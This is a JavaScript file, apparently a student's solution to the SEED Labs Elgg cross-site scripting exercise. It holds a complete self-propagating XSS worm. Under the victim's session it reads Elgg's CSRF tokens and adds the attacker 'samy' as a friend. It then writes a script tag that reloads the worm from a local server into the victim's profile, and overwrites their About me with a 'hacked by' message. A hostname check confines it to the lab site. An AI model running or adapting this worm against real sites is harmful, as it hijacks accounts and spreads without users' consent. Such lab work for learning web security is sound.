/*
 * worm.js — SEED Elgg lab (http://www.seed-server.com)
 *
 * Bản adapt từ attack/worm.js cho lab SEED:
 *   attacker = samy (GUID 59), nạn nhân = alice/boby/charlie.
 * Chỉ chạy khi hostname là www.seed-server.com (lab cục bộ).
 *
 * 3 hành động dưới phiên nạn nhân:
 *   (a) tự kết bạn với samy
 *   (b) chép payload vào Brief Description của nạn nhân
 *   (c) đổi About me thành "Tài khoản này đã bị Hack bởi <MSV>"
 */

(function () {
  "use strict";

  var LAB_HOST = "www.seed-server.com";
  var ATTACKER_GUID = 59;                         // samy
  var MSV = "23001913";
  var WORM_URL = "http://127.0.0.1:8000/worm.js";

  var PAYLOAD = '<script src="' + WORM_URL + '"><\/script>';
  var HACK_MSG = "Tài khoản này đã bị Hack bởi " + MSV;

  if (window.location.hostname !== LAB_HOST) {
    return;
  }
  if (window.__wormRan) {
    return;
  }
  window.__wormRan = true;
  window.__wormLab = { status: "waiting" };

  function siteUrl() {
    var wwwroot = (typeof elgg !== "undefined" && elgg.config && elgg.config.wwwroot) ? elgg.config.wwwroot : "";
    if (typeof wwwroot === "string" && wwwroot !== "") {
      return wwwroot.charAt(wwwroot.length - 1) === "/" ? wwwroot : wwwroot + "/";
    }
    return window.location.origin + "/";
  }

  function ready() {
    return typeof elgg !== "undefined" &&
      elgg.session && elgg.session.user &&
      elgg.security && elgg.security.token &&
      elgg.security.token.__elgg_ts && elgg.security.token.__elgg_token;
  }

  function attack() {
    var user = elgg.session.user;
    var sec = elgg.security.token;
    if (!user || !user.guid) {
      return false;
    }
    if (Number(user.guid) === ATTACKER_GUID) {
      window.__wormLab.status = "attacker-skip";
      return true;
    }

    var site = siteUrl();
    var guid = encodeURIComponent(user.guid);
    var name = encodeURIComponent(user.name || "");
    var ts = encodeURIComponent(sec.__elgg_ts);
    var token = encodeURIComponent(sec.__elgg_token);

    // (a) kết bạn với samy
    new Image().src = site + "action/friends/add?friend=" + ATTACKER_GUID +
      "&__elgg_ts=" + ts + "&__elgg_token=" + token;

    // (b) + (c) sửa hồ sơ nạn nhân
    var body =
      "briefdescription=" + encodeURIComponent(PAYLOAD) +
      "&accesslevel%5Bbriefdescription%5D=2" +
      "&description=" + encodeURIComponent(HACK_MSG) +
      "&accesslevel%5Bdescription%5D=2" +
      "&name=" + name +
      "&guid=" + guid +
      "&__elgg_ts=" + ts +
      "&__elgg_token=" + token;

    var xhr = new XMLHttpRequest();
    xhr.open("POST", site + "action/profile/edit", true);
    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
    xhr.onload = function () { window.__wormLab.status = "done:" + xhr.status; };
    xhr.onerror = function () { window.__wormLab.status = "error"; };
    xhr.send(body);
    return true;
  }

  window.__wormLab.status = "polling";
  if (ready()) {
    attack();
    return;
  }

  var startedAt = Date.now();
  var timer = setInterval(function () {
    if (ready()) {
      clearInterval(timer);
      attack();
    } else if (Date.now() - startedAt > 10000) {
      clearInterval(timer);
      window.__wormLab.status = "timeout";
    }
  }, 50);
})();
